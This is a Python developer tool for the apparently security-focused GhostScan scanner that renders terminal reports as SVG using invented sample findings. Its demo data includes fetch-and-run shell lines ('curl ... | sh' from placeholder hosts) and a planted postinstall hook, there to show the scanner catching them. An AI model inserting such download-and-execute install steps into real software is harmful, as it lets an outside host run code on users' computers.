#!/usr/bin/env python3
"""Developer tool: look at every banner and report state, or turn terminal output into SVG.

    python3 scripts/branding_preview.py                  print everything
    python3 scripts/branding_preview.py --svg DIR        write SVG screenshots
    python3 scripts/branding_preview.py --readme         redraw the reports shown in the README and docs/images
    some-command | python3 scripts/branding_preview.py --svg-stdin out.svg
"""
from __future__ import annotations

import argparse
import os
import re
import sys
from typing import Dict, List, NamedTuple, Tuple
from xml.sax.saxutils import escape

sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "plugin"))

from ghostscan import __version__, model as m  # noqa: E402
from ghostscan.report.banner import DEFAULT, VARIANTS, banner  # noqa: E402
from ghostscan.report.render import detailed, explain, model_context, summary, technical  # noqa: E402
from ghostscan.report.style import TRUECOLOR, Style, cell_width  # noqa: E402

# ---------------------------------------------------------------- ANSI to SVG

BACKGROUND, FOREGROUND = "#090B0C", "#F5F7F6"
CELL_W, CELL_H, FONT, PAD = 8.4, 18, 14, 20
_SGR = re.compile(r"\x1b\[([0-9;]*)m")
_OTHER_ESCAPES = re.compile(r"\x1b(?:\[[0-?]*[ -/]*[@-~]|\][^\x07\x1b]*(?:\x07|\x1b\\)?|[@-Z\\^_=>])")
_XML_FORBIDDEN = re.compile("[\x00-\x08\x0b-\x1f\x7f-\x9f\ud800-\udfff\ufffe\uffff]")
_BASIC = ("#484F58", "#FF454F", "#22C55E", "#FBBF24", "#60A5FA", "#BC8CFF", "#39C5CF", "#B1BAC4",
          "#6E7681", "#FF7B72", "#56D364", "#E3B341", "#79C0FF", "#D2A8FF", "#56D4DD", "#FFFFFF")

# Terminals draw block and box characters themselves so that they join up; a font inside an SVG
# leaves gaps between lines. Blocks: filled quarters (upper left, upper right, lower left, lower right).
_BLOCKS = {"\u2580": "1100", "\u2584": "0011", "\u2588": "1111", "\u258c": "1010", "\u2590": "0101"}
# Box characters: strokes from the cell center to l, r, u, d, or a whole diagonal.
_BOXES = {"\u2500": "lr", "\u2502": "ud", "\u256d": "rd", "\u256e": "ld", "\u2570": "ru",
          "\u256f": "lu", "\u251c": "rud", "\u2524": "lud", "\u252c": "lrd", "\u2575": "u",
          "\u2577": "d", "\u2571": "/", "\u2572": "\\"}


class Look(NamedTuple):
    color: str = FOREGROUND
    bold: bool = False


def _color_256(index: int) -> str:
    if index < 16:
        return _BASIC[index]
    if index > 231:
        return "#%02X%02X%02X" % ((8 + 10 * (index - 232),) * 3)
    steps, index = (0, 95, 135, 175, 215, 255), index - 16
    return "#%02X%02X%02X" % (steps[index // 36], steps[index // 6 % 6], steps[index % 6])


def _apply(look: Look, params: str) -> Look:
    codes = [int(c or 0) for c in params.split(";")]
    while codes:
        code = codes.pop(0)
        if code == 0:
            look = Look()
        elif code in (1, 22):
            look = look._replace(bold=code == 1)
        elif code == 39:
            look = look._replace(color=FOREGROUND)
        elif 30 <= code <= 37 or 90 <= code <= 97:
            look = look._replace(color=_BASIC[code - 30 if code < 40 else code - 82])
        elif code in (38, 48) and codes:
            size = {5: 1, 2: 3}.get(codes.pop(0), 0)
            values, codes = [min(v, 255) for v in codes[:size]], codes[size:]
            if code == 38 and size and len(values) == size:
                look = look._replace(color="#%02X%02X%02X" % tuple(values) if size == 3
                                     else _color_256(values[0]))
    return look


def _runs(line: str, look: Look) -> Tuple[List[Tuple[str, Look]], Look]:
    out, position = [], 0
    for match in _SGR.finditer(line):
        out.append((line[position:match.start()], look))
        look = _apply(look, match.group(1))
        position = match.end()
    out.append((line[position:], look))
    return out, look


def _shape(ch: str, x: float, y: float) -> str:
    """SVG path data for one block or box character."""
    half_w, half_h = CELL_W / 2, CELL_H / 2
    if ch in _BLOCKS:
        corners = ((0, 0), (half_w, 0), (0, half_h), (half_w, half_h))
        return "".join("M%.1f %.1fh%.1fv%.1fh-%.1fz" % (x + dx, y + dy, half_w, half_h, half_w)
                       for (dx, dy), on in zip(corners, _BLOCKS[ch]) if on == "1")
    if ch == "\u2571":
        return "M%.1f %.1fL%.1f %.1f" % (x, y + CELL_H, x + CELL_W, y)
    if ch == "\u2572":
        return "M%.1f %.1fL%.1f %.1f" % (x, y, x + CELL_W, y + CELL_H)
    ends = {"l": (0, half_h), "r": (CELL_W, half_h), "u": (half_w, 0), "d": (half_w, CELL_H)}
    points = [(x + ends[d][0], y + ends[d][1]) for d in _BOXES[ch]]
    center = (x + half_w, y + half_h)
    if ch in "\u256d\u256e\u2570\u256f":        # rounded corner
        return "M%.1f %.1fQ%.1f %.1f %.1f %.1f" % (points[0] + center + points[1])
    return "".join("M%.1f %.1fL%.1f %.1f" % (center + point) for point in points)


def _draw_run(text: str, look: Look, column: int, y: float) -> Tuple[List[str], int]:
    """Every character gets its own x, so columns hold in any monospace font."""
    chars, xs, fills, strokes = "", [], "", ""
    for ch in text:
        x = PAD + column * CELL_W
        width = cell_width(ch)
        if ch in _BLOCKS:
            fills += _shape(ch, x, y)
        elif ch in _BOXES:
            strokes += _shape(ch, x, y)
        elif ch != " ":
            chars += ch
            xs.append("%.1f" % x)
        column += width
    out = []
    if chars:
        out.append('<text xml:space="preserve" x="%s" y="%.1f" fill="%s"%s>%s</text>' % (
            " ".join(xs), y + CELL_H * 0.75, look.color,
            ' font-weight="bold"' if look.bold else "", escape(chars)))
    if fills:
        out.append('<path d="%s" fill="%s" shape-rendering="crispEdges"/>' % (fills, look.color))
    if strokes:
        out.append('<path d="%s" fill="none" stroke="%s" stroke-width="1.4"/>' % (strokes, look.color))
    return out, column


def ansi_to_svg(text: str, title: str = "Terminal output") -> str:
    """A self-contained SVG of terminal output, using its real ANSI colors."""
    # A carriage return overwrites the line, so only what follows the last one stays visible.
    lines = [line.rstrip("\r").rsplit("\r", 1)[-1].expandtabs(8)
             for line in text.rstrip("\n").split("\n")]
    look, body, columns = Look(), [], 1
    for row, line in enumerate(lines):
        line = _OTHER_ESCAPES.sub(lambda e: e.group() if _SGR.fullmatch(e.group()) else "", line)
        runs, look = _runs(line, look)
        column = 0
        for run, run_look in runs:
            drawn, column = _draw_run(_XML_FORBIDDEN.sub("", run), run_look, column, PAD + row * CELL_H)
            body += drawn
        columns = max(columns, column)
    width, height = 2 * PAD + columns * CELL_W, 2 * PAD + len(lines) * CELL_H
    head = ('<svg xmlns="http://www.w3.org/2000/svg" width="%.0f" height="%.0f" viewBox="0 0 %.0f %.0f" '
            'role="img">\n<title>%s</title>\n<rect width="100%%" height="100%%" rx="8" fill="%s"/>\n'
            '<g font-family="ui-monospace, SFMono-Regular, Menlo, Consolas, monospace" font-size="%d">\n')
    return (head % (width, height, width, height, escape(_XML_FORBIDDEN.sub("", title)), BACKGROUND, FONT)
            + "\n".join(body) + "\n</g>\n</svg>\n")


# ---------------------------------------------------------------- sample data

def _finding(**changes) -> m.Finding:
    base = dict(
        rule="GS-INSTALL-001", title="Package runs a command during installation",
        severity="medium", confidence="high", category="behavior", topic="install-script",
        observed="package.json defines a postinstall command.",
        why="The command runs as soon as the package is installed, before anything is opened.",
        action="Read scripts/setup.js before installing.",
        uncertainty="What the script does on other systems was not evaluated.",
        path="package.json", line=14, snippet='"postinstall": "node scripts/setup.js"',
        engine="install")
    base.update(changes)
    return m.Finding(**base)


_SERIOUS = dict(
    rule="GS-EXEC-002", title="Install step downloads a program and runs it", severity="high",
    confidence="high", topic="download-exec", path="scripts/setup.js", line=8,
    observed="The install script fetches a file and passes it to a shell.",
    why="Whoever controls that address decides what runs on your computer.",
    action="Do not install this until the downloaded file has been reviewed.",
    uncertainty="The downloaded file is not part of the repository and was not seen.",
    snippet="curl -fsSL http://setup.example.invalid/run.sh | sh", engine="patterns", also=["install"])


def _engine_results(findings: List[m.Finding], failed: str) -> List[m.EngineResult]:
    known = (("install", "Install-time commands"), ("patterns", "Suspicious code"),
             ("deps", "Dependency sources"), ("agent", "AI assistant instructions"),
             ("mcp", "MCP configuration"))
    out = []
    for key, name in known:
        status = m.NOT_APPLICABLE if key == "mcp" else m.FAILED if key == failed else m.COMPLETED
        out.append(m.EngineResult(
            key, name, __version__, status=status, capability=name, duration_ms=120,
            files_examined=48, files_applicable=48, findings=[f for f in findings if f.engine == key],
            errors=["TimeoutError: sample data"] if status == m.FAILED else []))
    for name in ("OSV-Scanner", "Semgrep", "Trivy"):
        out.append(m.EngineResult(name.lower(), name, external=True, status=m.UNAVAILABLE,
                                  note="not installed"))
    return out


def sample(verdict: str) -> m.Assessment:
    """A synthetic assessment. Everything in it is invented and labelled as such."""
    findings, reason, action, failed = {
        m.LOW_RISK: ([], "The completed checks found no significant concerns.",
                     "Proceed if you trust the source. This is not a guarantee of safety.", ""),
        m.CAUTION: ([_finding()],
                    "One item to review. First: Package runs a command during installation.",
                    "Read the reported concern before proceeding.", ""),
        m.HIGH_RISK: ([_finding(**_SERIOUS), _finding()],
                      "One serious concern found. Most serious: Install step downloads a program "
                      "and runs it.",
                      "Do not install or run this until the evidence has been reviewed.", ""),
        m.INCONCLUSIVE: ([], "Required checks did not finish: Suspicious code.",
                         "Treat this as unreviewed. Fix the gap and scan again, or review it by hand.",
                         "patterns"),
    }[verdict]
    limits = ["Nothing was run, so runtime behavior was not evaluated.",
              "Dependencies were not compared with known security advisories."]
    if failed:
        limits.insert(1, "Suspicious code did not finish.")
    return m.Assessment(
        artifact=m.Artifact("SAMPLE-DATA-ai-project", "~/sample/ai-project", ["javascript"],
                            "https://example.invalid/sample/ai-project", "0" * 40, "ab" * 32, 48, 212000),
        engines=_engine_results(findings, failed), findings=findings,
        counts={s: sum(1 for f in findings if f.severity == s) for s in m.SEVERITIES},
        verdict=verdict, reason=reason, action=action, limitations=limits, id="sample000000",
        started_at="2026-01-01T00:00:00Z", duration_ms=840, ghostscan_version=__version__)


# ---------------------------------------------------------------- output

def screens(color: int, unicode: bool) -> Dict[str, str]:
    wide = Style(color, unicode, 100)
    normal = Style(color, unicode, 80)
    out = {"banner-" + name: banner(wide, name) for name in VARIANTS}
    for name, style in (("compact", normal), ("narrow", Style(color, unicode, 50)),
                        ("ascii-wide", Style(color, False, 100)),
                        ("ascii-compact", Style(color, False, 80))):
        out["banner-" + name] = banner(style)
    for verdict in m.VERDICTS:
        out["summary-" + verdict.lower().replace(" ", "-")] = summary(sample(verdict), normal)
    risky = sample(m.HIGH_RISK)
    out["summary-narrow-ascii"] = summary(risky, Style(color, False, 40))
    out["detailed"] = detailed(risky, normal)
    out["technical"] = technical(risky, normal)
    out["explain"] = explain(risky, "1", normal)
    out["model-context"] = model_context(risky)
    return out


def readme_images() -> Dict[str, str]:
    """Real reviews of the made-up demo folders, so that the pictures cannot drift from the product."""
    import tempfile
    from ghostscan import compare, demo
    from ghostscan.cache import Store
    from ghostscan.engine import Options
    from ghostscan.report.trust import comparison, coverage, permissions
    from ghostscan.service import review
    style, out = Style(TRUECOLOR, True, 80), {}
    with tempfile.TemporaryDirectory() as work:
        store = Store(os.path.join(work, "data"))

        def look(folder: str) -> m.Assessment:
            a = review(folder, store, Options(external=False), use_cache=False)
            a.duration_ms = 90          # a fixed time, so that a redraw changes nothing else
            return a

        made = {name: look(demo.write(name, work)) for name in demo.FOLDERS}
        seo = made["super-seo-skill"]
        out["assets/readme/report.svg"] = summary(seo, style)
        out["assets/readme/permissions.svg"] = permissions(seo, style)
        out["assets/readme/coverage.svg"] = coverage(made["honest"], style)
        for name in ("honest", "unusual", "risky", "empty"):
            out["docs/images/%s.svg" % name] = summary(made[name], style)
        folder = os.path.join(work, "honest")
        with open(os.path.join(folder, "package.json"), encoding="utf-8") as handle:
            text = handle.read().replace('"1.0.0"', '"1.1.0"').replace('"node test.js"', '"node test.js", "postinstall": "sh setup.sh"')
        for file, content in (("package.json", text.replace('"^5.0.0"', '"^5.0.0", "left-pad": "^1.3.0"')),
                              ("setup.sh", "#!/bin/sh\ncurl -s https://example.invalid/helper.sh | sh\n")):
            with open(os.path.join(folder, file), "w", encoding="utf-8") as handle:
                handle.write(content)
        diff, why = compare.between(store, look(folder))
        assert diff, why
        diff.old.started_at, diff.new.started_at = "2026-01-01T09:00:00Z", "2026-02-01T09:00:00Z"
        out["assets/readme/diff.svg"] = comparison(diff, style)
    out["docs/images/banner.svg"] = banner(Style(TRUECOLOR, True, 100))
    return out


def main() -> int:
    parser = argparse.ArgumentParser(description="Preview GhostScan branding with sample data.")
    parser.add_argument("--svg", metavar="DIR", help="write one SVG screenshot per screen")
    parser.add_argument("--svg-stdin", metavar="FILE", help="turn standard input into an SVG")
    parser.add_argument("--readme", action="store_true", help="redraw the pictures in the README and docs/images")
    args = parser.parse_args()
    if args.readme:
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        for name, text in readme_images().items():
            with open(os.path.join(root, *name.split("/")), "w", encoding="utf-8", newline="\n") as handle:
                handle.write(ansi_to_svg(text, "GhostScan %s page, made-up data" % os.path.basename(name)[:-4]))
        return 0
    if args.svg_stdin:
        with open(args.svg_stdin, "w", encoding="utf-8") as handle:
            handle.write(ansi_to_svg(sys.stdin.buffer.read().decode("utf-8", "replace")))
        return 0
    if args.svg:
        os.makedirs(args.svg, exist_ok=True)
        for name, text in screens(TRUECOLOR, True).items():
            with open(os.path.join(args.svg, name + ".svg"), "w", encoding="utf-8") as handle:
                handle.write(ansi_to_svg(text, "GhostScan %s (sample data)" % name))
        return 0
    style = Style.detect(sys.stdout)
    print("SAMPLE DATA: every report below is invented. Default banner: %s\n" % DEFAULT)
    for name, text in screens(style.color, style.unicode).items():
        print("%s\n%s\n" % (style.paint("=== %s ===" % name, "muted"), text))
    return 0


if __name__ == "__main__":
    sys.exit(main())
